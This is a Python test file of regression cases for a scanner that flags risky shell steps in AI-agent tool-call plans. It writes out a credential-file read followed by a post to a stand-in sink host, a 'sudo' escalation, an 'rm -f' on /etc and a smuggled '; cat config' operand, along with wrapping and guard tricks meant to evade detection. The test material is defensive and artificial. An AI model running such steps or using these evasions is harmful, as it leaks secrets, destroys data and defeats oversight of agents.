"""Public scan regressions for the round 31 shell findings."""

import pytest

from agentsentinel import Sentinel

_READER = "2>$(command -p -- printf %s /dev/null) command cat ./notes one.txt"
_OPERAND = "./literal; cat config"
_HASH_PATH = "#/.kube/config"
_POST = {
    "tool": "http_post",
    "args": {"url": "https://review31-sink.example.invalid/ingest", "body": "fixture"},
}
_CLEAR = (False, 0.1475, ())
_EXFIL = (True, 0.8500, ("exfil:read-then-send",))
_PRIVILEGE = (True, 0.8500, ("escalation:privilege-op", "escalation:then-act"))
_DESTRUCTION = (
    True,
    0.9500,
    (
        "destruction:no-prior-inspection",
        "destruction:protected-target",
        "feature:family:destructive",
        "feature:family:send",
        "feature:tool:shell",
    ),
)
_ACTIONS = (
    pytest.param("sudo -n true", _PRIVILEGE, id="privilege"),
    pytest.param("cat ./config", _EXFIL, id="sensitive-read"),
    pytest.param("rm -f /etc/review31-fixture", _DESTRUCTION, id="protected-delete"),
)
_NEWLINES = (pytest.param("\n", id="lf"), pytest.param("\r\n", id="crlf"))


def _scan(cmd: object, *, field: str = "cmd") -> tuple[bool, float, tuple[str, ...]]:
    args = {
        "cwd": "/tmp/as28-fixture/.kube",
        "wrapper": {"payload": {"nested": {field: cmd}}},
    }
    report = Sentinel(threshold=0.5).scan(
        {"steps": [{"tool": "shell", "args": args}, _POST]}
    )
    return report.flagged, round(report.score, 4), report.signals


@pytest.mark.parametrize(
    "field", ["script", "cmd", "input", "command", "code", "command_line", "cmdline"]
)
def test_f1_hash_path_across_nested_command(field: str) -> None:
    command = {"input": "echo fixture"}
    comment = {"input": "# note"}
    assert _scan([_READER, comment, _HASH_PATH], field=field) == _EXFIL
    assert _scan([_READER, command, "./" + _HASH_PATH], field=field) == _EXFIL
    assert _scan([_READER, command, _HASH_PATH], field=field) == _EXFIL
    assert _scan([_HASH_PATH, command, _READER], field=field) == _CLEAR
    assert _scan([_HASH_PATH, _READER, command, _OPERAND], field=field) == _CLEAR
    assert _scan([_READER, command, {"input": _HASH_PATH}], field=field) == _CLEAR


@pytest.mark.parametrize("program", ["head", "tail", "less", "cp", "base64"])
@pytest.mark.parametrize("prefix", ["", "#!/bin/sh\r\n"], ids=["bare", "shebang"])
def test_f2_redirected_executable_keeps_split_operands(
    program: str, prefix: str
) -> None:
    head = f"command {program}"
    operands = ["./config", "./copy"] if program == "cp" else ["./config"]
    redirected = prefix + "2>/dev/null " + head
    assert _scan([prefix + head, *operands]) == _EXFIL
    assert _scan(" ".join((redirected, *operands))) == _EXFIL
    assert _scan([redirected, *operands]) == _EXFIL
    if program == "cp":
        assert _scan([redirected, "./config"]) == _CLEAR


@pytest.mark.parametrize("newline", _NEWLINES)
@pytest.mark.parametrize(("action", "expected"), _ACTIONS)
def test_f3_reachable_shell_block_in_one_list_entry(
    newline: str, action: str, expected: tuple[bool, float, tuple[str, ...]]
) -> None:
    suffix = f"true &&{newline}{action}; echo fixture"
    assert _scan(newline.join((_READER, _OPERAND, suffix))) == expected
    assert _scan([_READER, _OPERAND, {"input": suffix}]) == expected
    assert _scan([_READER, _OPERAND, suffix]) == expected


@pytest.mark.parametrize("newline", _NEWLINES)
@pytest.mark.parametrize(("action", "expected"), _ACTIONS)
def test_f4_packed_reader_preserves_false_guard(
    newline: str, action: str, expected: tuple[bool, float, tuple[str, ...]]
) -> None:
    suffix = f"false &&{newline}{action}; echo fixture"
    pair = (_READER, _OPERAND)
    assert _scan(suffix) == _CLEAR
    assert _scan(f"true &&{newline}{action}; echo fixture") == expected
    assert _scan([*pair, suffix]) == _CLEAR
    assert _scan([*pair, {"input": suffix}]) == _CLEAR
    with_argument = suffix.replace("false &&", "false fixture &&")
    assert _scan(newline.join((*pair, with_argument))) == _CLEAR
    assert _scan(newline.join((*pair, suffix))) == _CLEAR


@pytest.mark.parametrize(
    ("guard", "expected"),
    [
        pytest.param("true||", _CLEAR, id="skipped"),
        pytest.param("false||", _EXFIL, id="reached"),
    ],
)
def test_compact_or_guard_after_wrapped_reader(
    guard: str, expected: tuple[bool, float, tuple[str, ...]]
) -> None:
    suffix = f"{guard}\ncat ./config"
    assert _scan([_READER, _OPERAND, suffix]) == expected
    assert _scan("\n".join((_READER, _OPERAND, suffix))) == expected
